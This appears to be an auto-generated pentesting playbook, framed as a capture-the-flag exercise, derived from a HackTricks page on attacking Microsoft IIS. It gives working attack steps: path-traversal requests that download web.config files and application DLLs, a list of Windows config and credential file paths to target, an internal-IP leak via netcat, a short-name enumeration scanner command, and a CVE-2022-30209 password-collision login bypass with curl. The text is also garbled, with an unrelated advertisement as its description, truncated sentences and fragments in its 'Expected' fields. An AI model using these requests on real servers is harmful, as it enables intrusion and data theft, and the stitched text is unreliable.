# IIS - Internet Information Services

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BE8DA8328EB34F76`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/pentesting-web/iis-internet-information-services.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/iis-internet-information-services.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %} Test executable file extensions: asp aspx config php

## Concept

You can try to enumerate folders and files inside every discovered folder (even if it's requiring Basic Authentication) using this technique.\ The main limitation of this technique if the server is vulnerable is that it can only find up to the first 6 letters of the name of each file/folder and the first 3 letters of the extension of the files. You can use https://github.com/irsdl/IIS-ShortName-Scanner to test for this vulnerability:java -jar iis_shortname_scanner.jar 2 20 http://{target_ip}/dev/dca66d38fd916317687e1390a420c3fc/db/ Original research: https://soroush.secproject.com/downloadable/microsoft\_iis\_tilde\_character\_vulnerability\_feature.pdf You can also use metasploit: use scann

## Objective

Reproduce the documented solution for IIS - Internet Information Services and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Internal IP Address disclosure
- Exploring Binary Files
- Namespaces and Web.Config
- Downloading DLLs

## Tools

curl, netcat, python, file, openssl

## Phases

### analysis: Internal IP Address disclosure

On any IIS server where you get a 302 you can try stripping the Host header and using HTTP/1.0 and inside the response the Location header could point you to the internal IP address: Response disclosing the internal IP:

```bash
nc -v domain.com 80
openssl s_client -connect domain.com:443
```

**Expected:** GET / HTTP/1.0       

HTTP/1.1 302 Moved Temporarily
Cache-Control: no-cache
Pragma: no-cache
Location: https://{target_ip}/owa/
Server: Microsoft-IIS/10.0
X-FEServer: NHEXCHANGE2016

### analysis: **Exploring Binary Files**

An example of accessing the web.config file is shown below: This request reveals various settings and dependencies, such as: EntityFramework version AppSettings for webpages, client validation, and JavaScript System.web configurations for authentication and runtime System.webServer modules settings Runtime assembly bindings for numerous libraries like Microsoft.Owin, Newtonsoft.Json, and System.Web.Mvc These settings indicate that certain files, such as /bin/WebGrease.dll, are located within the

Documented artifact:
GET /download_page?id=..%2f..%2fweb.config HTTP/1.1
Host: example-mvc-application.minded

**Expected:** shown below: This request reveals various settings and dependencies, such as: EntityFramework version AppSettings for webpages, client validation, and JavaScript System.

### analysis: **Namespaces and Web.Config**

MVC applications also define additional web.config files for specific namespaces to avoid repetitive declarations in each file, as demonstrated with a request to download another web.config:

Documented artifact:
GET /download_page?id=..%2f..%2fViews/web.config HTTP/1.1
Host: example-mvc-application.minded

### analysis: **Downloading DLLs**

The mention of a custom namespace hints at a DLL named "WebApplication1" present in the /bin directory. Following this, a request to download the WebApplication1.dll is shown: This suggests the presence of other essential DLLs, like System.Web.Mvc.dll and System.Web.Optimization.dll, in the /bin directory. In a scenario where a DLL imports a namespace called WebApplication1.Areas.Minded, an attacker might infer the existence of other web.config files in predictable paths, such as /area-name/View

Documented artifact:
GET /download_page?id=..%2f..%2fbin/WebApplication1.dll HTTP/1.1
Host: example-mvc-application.minded

**Expected:** shown: This suggests the presence of other essential DLLs, like System.

### analysis: Common files

From here

Documented artifact:
C:\Apache\conf\httpd.conf
C:\Apache\logs\access.log
C:\Apache\logs\error.log
C:\Apache2\conf\httpd.conf
C:\Apache2\logs\access.log
C:\Apache2\logs\error.log
C:\Apache22\conf\httpd.conf
C:\Apache22\logs\access.log
C:\Apache22\logs\error.log
C:\Apache24\conf\httpd.conf
C:\Apache24\logs\access.log
C:\Apache24\logs\error.log
C:\Documents and Settings\Administrator\NTUser.dat
C:\php\php.ini
C:\php4\php.ini
C:\php5\php.ini
C:\php7\php.ini
C:\Program Files (x86)\Apache Group\Apache\conf\httpd.conf
C:\Program Files (x86)\Apache Group\Apache\logs\access.log
C:\Program Files (x86)\Apache Group\Apache\logs\error.log
C:\Program Files (x86)\Apache Group\Apache2\conf\httpd.conf
C:\Program Files (x86)\Apache Group\Apache2\logs\access.log
C:\Program Files (x86)\Apache Group\Apache2\logs\error.log
c:\Program Files (x86)\php\php.ini"
C:\Program Files\Apache Group\Apache\conf\httpd.conf
C:\Program Files\Apache Group\Apache\conf\logs\access.log
C:\Program Files\Apache Group\Apache\conf\logs\error.log
C:\Program Files\Apache Group\Apache2\conf\httpd.conf
C:\Program Files\Apache Group\Apache2\conf\logs\access.log
C:\Program Files\Apache Group\Apache2\conf\logs\error.log
C:\Program Files\FileZilla Server

### exploitation: IIS Authentication Bypass with cached passwords (CVE-2022-30209)

Full report here: A bug in the code didn't properly check for the password given by the user, so an attacker whose password hash hits a key that is already in the cache will be able to login as that user .

**Expected:** # script for sanity check
> type test.py
def HashString(password):
    j = 0    
    for c in map(ord, password):
        j = c + (101*j)&0xffffffff
    return j

assert HashString('test-for-CVE-2022-30209-auth-bypass') == HashString('ZeeiJT')

# before the successful login
> curl -I -su 'orange:ZeeiJT' 'http:///protected/' | findstr HTTP
HTTP/1.1 401 Unauthorized

# after the successful login
> curl -I -su 'orange:ZeeiJT' 'http:///protected/' | findstr HTTP
HTTP/1.1 200 OK

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/pentesting-web/iis-internet-information-services.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/iis-internet-information-services.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
